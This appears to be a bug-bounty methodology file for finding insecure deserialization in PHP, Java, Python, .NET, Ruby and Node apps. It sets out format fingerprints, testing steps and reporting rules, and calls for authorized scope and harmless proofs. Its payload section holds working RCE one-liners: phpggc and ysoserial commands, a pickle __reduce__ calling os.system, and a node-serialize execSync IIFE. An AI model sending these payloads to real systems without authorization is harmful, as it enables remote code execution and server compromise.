---
name: hunt-deserialization
description: Insecure deserialization — PHP, Java, Python, Node.js, .NET, Ruby. Object injection, gadget chains, RCE.
---

# DESERIALIZATION HUNTING — 3 BULLETS MAX

**Core:** User-supplied serialized data executed without validation = RCE.

## DETECTION
```bash
# PHP: look for O: or a: in cookies/responses
curl -s "https://target.com/" | grep -oE "[Oa]:[0-9]+:\"[a-zA-Z]+\""
# Java: magic bytes AC ED 00 05 or base64 rO0AB
curl -s "https://target.com/" | grep -c "rO0AB"
# Python: pickle magic bytes 80 04 95
curl -s "https://target.com/" | grep -c "gANj"
# .NET: ViewState starts with /wEP
curl -s "https://target.com/" | grep -oE "/wEP[a-zA-Z0-9+/=]+"
```

## ENGINE PAYLOADS
```
PHP:     phpggc Laravel/RCE1 system 'id'
Java:    java -jar ysoserial.jar CommonsCollections1 'id' > payload.bin
Python:  pickle.dumps(type('',(),{'__reduce__':lambda s:(os.system,('id',))})())
.NET:    ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "id"
Node.js: node-serialize IIFE: {rce:function(){require('child_process').execSync('id')}}
```

## CHAINS
```
Deserialization → RCE → full server compromise → Critical
Deserialization → file read → secrets → infrastructure access → Critical
Deserialization → database access → mass data exfil → Critical
```

## FORMAT FINGERPRINTING

Decode first, guess second. Base64-decode every cookie, hidden field, blob parameter, and message-queue payload, then read the first bytes:

```
Java native     AC ED 00 05            base64: rO0AB        readObject / ObjectInputStream
Java (Jackson)  {"@class": "..."}      JSON with type metadata / default typing on
PHP native      O:8:"stdClass":...     a: = array, s: = string, i: = int
PHP phar        <?php __HALT_COMPILER  phar archive metadata unserialized on phar:// access
Python pickle   \x80\x04\x95          base64: gASV / gANj  GLOBAL/STACK_GLOBAL opcodes inside
Python YAML     !!python/object:...    unsafe yaml.load
.NET BinaryFmt  00 01 00 00 00 FF FF FF FF   base64: AAEAAAD/////
.NET ViewState  /wEP...                needs machineKey to forge if MAC on
.NET JSON.NET   "$type":"Namespace.Class, Assembly"  TypeNameHandling != None
Ruby Marshal    \x04\x08               base64: BA h...     Marshal.load on cookies/blobs
Ruby/Rails      signed cookie = Marshal + secret_key_base leak → forge anything
Node            _$$ND_FUNC$$_          node-serialize / funcster function revival
```

Also inventory non-obvious sinks: session stores (Redis/memcached holding pickles/Java objects), cache-poisoning paths into shared caches the server later deserializes, import/export features, "remember me" tokens.

## TESTING WORKFLOW

1. **Map every serialized blob** the app accepts: cookies, params, headers, uploads, API fields. Note which are signed/encrypted — a valid HMAC you cannot forge usually ends that path; test tamper rejection once and move on.
2. **Corrupt deliberately.** Flip bytes in an otherwise valid blob. A distinct error, stack trace, or 500 vs the clean rejection tells you a real deserializer parsed it — and stack traces leak class names, libraries, and versions. That is your classpath inventory.
3. **Prove reachability blind-safe first** (below) before sending any code-exec chain.
4. **Fingerprint the gadget surface**: Java — commons-collections 3.x vs 4.x, Spring, Groovy, JDK version (post-8u191 and JEP 290 filters kill many classic chains); PHP — framework + installed packages via error paths/composer leaks, then `phpggc -l`; .NET — which formatter and whether type restrictions apply.
5. **Escalate one step at a time**: DNS proof → harmless command (`id`, `whoami`, `hostname`) → only then document the RCE. Stop there.

## BLIND DETECTION (no output channel)

```
- Java URLDNS gadget: triggers DNS lookup from a HashMap readObject — ZERO code
  execution, safe first proof the stream is really deserialized. Watch your
  own DNS logs, or an HTTP callback at the built-in `oob` listener
  (`action=start` → embed `callback_url` + label → `action=poll`) when the
  target can route back to this host.
- Time-based: chain or payload that sleeps (PHP __destruct chains, Java
  Thread.sleep gadgets) — compare against baseline timing, 3 runs minimum.
- Error differential: valid header + garbage body vs fully garbage — different
  exceptions = parser reached your bytes.
- OOB write-back: payload that makes the server call your URL with a token,
  or store a record you can read elsewhere in the app.
```

A DNS hit from URLDNS proves *deserialization happens*, not RCE. Report it as such until a gadget chain executes.

## GADGET-CHAIN STRATEGY

Chains are assembled from classes already on the classpath — you arrange existing `readObject`/magic-method behavior; you do not upload code.

```
PHP:    magic methods are the chain links — __wakeup, __unserialize, __toString,
        __destruct, __get/__call. phpggc enumerates framework chains
        (Laravel, Symfony, Monolog, Guzzle-era). Phar: upload a phar disguised
        as an image; any phar:// file operation unserializes its metadata.
Java:   ysoserial families map to libraries: CommonsCollections (several
        variants per version), CommonsBeanutils, Spring, Hibernate, JRE8u20.
        If filters block one family, another library on the classpath may work.
        Also check RMI/JMX/T3 listeners — same chains, different front door.
Python: __reduce__ IS the gadget — any pickle.load of your bytes is already
        RCE; the only question is reachability. YAML unsafe load same.
.NET:   ysoserial.net per-formatter (BinaryFormatter, LosFormatter, ObjectState
        Formatter/ViewState, JSON.NET $type). ViewState needs the machineKey —
        leaked key in config/web.config turns it into unauthenticated RCE.
Ruby:   Marshal.load + ERB/eval-adjacent objects in old Rails/Rack stacks;
        universal chains exist for common gem sets.
Node:   node-serialize IIFE runs at parse time — no chain needed; rare in
        modern stacks, verify it is actually used.
```

Version discipline: record exact library/framework versions and test the chain locally against them. A chain built for the wrong commons-collections version fails silently and proves nothing.

## FALSE-POSITIVE TRAPS

- **Base64 ≠ serialized**: plenty of base64 decodes to plain JSON/text. Require magic bytes or type metadata.
- **Signed blobs**: integrity-protected data you cannot modify is not an injection point, however dangerous the format would be unsigned.
- **Whitelisting deserializers**: Java lookahead streams (validating ObjectInputStream) and .NET binders restrict classes — a parsed stream with every gadget class rejected is a dead end, not a finding.
- **Sandboxed loaders**: some frameworks deserialize into plain data structures only (no magic methods fire). Demonstrate a magic method or gadget firing before claiming impact.
- **Your DNS, their cron**: OOB callbacks can come from scanners/retries — use unique per-payload tokens and correlate timestamps.

## SAFE PROOF DISCIPLINE

Authorized scope only. Prove with DNS callbacks and `id`/`whoami` output — never destructive commands, persistence, or data exfiltration. Do not spray ysoserial payloads at endpoints not confirmed to parse the format. Log every payload sent (target, time, chain, token) so the program can correlate with their telemetry.

## REPORTING CHECKLIST

- [ ] Blob location (cookie/param/field), format, and magic bytes/type evidence
- [ ] How deserialization was confirmed (error differential, URLDNS callback token + timestamp)
- [ ] Gadget chain used, target library + version it applies to, and how that version was fingerprinted
- [ ] Exact proof command and its captured output (`id`, DNS hit) — nothing beyond proof
- [ ] Auth requirement stated (unauthenticated vs post-auth sink)
- [ ] Blind vs output-visible stated; impact claimed only as far as demonstrated
